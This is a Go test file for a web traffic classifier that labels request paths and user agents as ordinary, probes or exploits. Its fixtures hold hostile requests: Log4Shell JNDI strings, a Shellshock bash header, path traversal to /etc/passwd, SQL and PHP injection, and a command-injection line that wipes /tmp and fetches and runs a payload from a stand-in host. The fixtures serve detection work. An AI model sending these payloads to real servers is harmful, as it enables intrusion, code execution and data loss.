package websig

import (
	"strings"
	"testing"
)

func TestClassify(t *testing.T) {
	for _, tc := range []struct {
		target, ua string
		kind       string
		label      string // one label that must be present
	}{
		// Ordinary traffic: never flagged.
		{"/", "Mozilla/5.0", None, ""},
		{"/index.html", "", None, ""},
		{"/blog/my-post?id=3&utm_source=x", "", None, ""},
		{"/.well-known/acme-challenge/abc", "", None, ""},
		{"/.well-known/security.txt", "", None, ""},
		{"/assets/app.js", "", None, ""},
		{"/wp-content/uploads/2026/12/photo.png", "", None, ""},
		{"/search?q=a|shoes", "", None, ""},
		{"/static/old-logo.png", "", None, ""},
		{"/api/users/42", "python-requests/2.31", None, ""},
		{"/robots.txt", "", None, ""},
		{"/login", "", None, ""},
		{"/admin", "", None, ""},
		{"/tmp/report.pdf", "", None, ""},
		{"/vendor/bootstrap/css/bootstrap.min.css", "", None, ""},
		{"/credentials-policy", "", None, ""},
		{"/", "Mozilla/5.0 zgrab/0.x", None, ""}, // research scanner, not an attack tool
		// Exploits.
		{"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "", Exploit, "path traversal"},
		{"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "", Exploit, "system file read"},
		{"/?x=${jndi:ldap://198.51.100.1/a}", "", Exploit, "Log4Shell"},
		{"/?x=%24%7Bjndi%3Aldap%3A%2F%2Fa%2Fb%7D", "", Exploit, "Log4Shell"},
		{"/", "${jndi:ldap://198.51.100.1/a}", Exploit, "Log4Shell"},
		{"/", "() { :; }; /bin/bash -c 'id'", Exploit, "Shellshock"},
		{"/boaform/admin/formLogin", "", Exploit, "router/IoT exploit"},
		{"/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.1/x;sh+/tmp/x", "", Exploit, "command injection"},
		{"/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.1/x;sh+/tmp/x", "", Exploit, "router/IoT exploit"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "", Exploit, "PHP code injection"},
		{"/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array", "", Exploit, "PHP code injection"},
		{"/?id=1%20UNION%20SELECT%201,2,3", "", Exploit, "SQL injection"},
		{"/_ignition/execute-solution", "", Exploit, "Laravel Ignition RCE"},
		{"/", "sqlmap/1.7.2#stable (https://sqlmap.org)", Exploit, "attack tool sqlmap"},
		{"/", "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))", Exploit, "attack tool nuclei"},
		// Probes.
		{"/.env", "", Probe, "/.env"},
		{"/api/.env", "", Probe, "/api/.env"},
		{"/.git/config", "", Probe, "/.git/config"},
		{"/wp-login.php", "", Probe, "/wp-login.php"},
		{"/phpMyAdmin/index.php", "", Probe, "/phpmyadmin/index.php"},
		{"/backup.sql", "", Probe, "/backup.sql"},
		{"/server-status", "", Probe, "/server-status"},
		{"/wp-config.php.bak", "", Probe, "/wp-config.php.bak"},
	} {
		m := Classify(tc.target, tc.ua)
		if m.Kind != tc.kind {
			t.Errorf("%q / %q: kind %q, want %q (labels %v)", tc.target, tc.ua, m.Kind, tc.kind, m.Labels)
			continue
		}
		if tc.label != "" && !containsStr(m.Labels, tc.label) {
			t.Errorf("%q / %q: labels %v, want %q", tc.target, tc.ua, m.Labels, tc.label)
		}
	}
}

func containsStr(list []string, s string) bool {
	for _, v := range list {
		if v == s {
			return true
		}
	}
	return false
}

func TestParseDetail(t *testing.T) {
	target, ua := ParseDetail(`GET /.env HTTP/1.1\nUser-Agent: Mozilla/5.0 (l9scan/2.0)`)
	if target != "/.env" || ua != "Mozilla/5.0 (l9scan/2.0)" {
		t.Fatalf("%q %q", target, ua)
	}
	if target, ua := ParseDetail("GET /x HTTP/1.0"); target != "/x" || ua != "" {
		t.Fatalf("%q %q", target, ua)
	}
	if m := Classify(ParseDetail(`GET /?a=${jndi:x} HTTP/1.1`)); m.Kind != Exploit || !strings.Contains(strings.Join(m.Labels, ","), "Log4Shell") {
		t.Fatalf("%+v", m)
	}
}
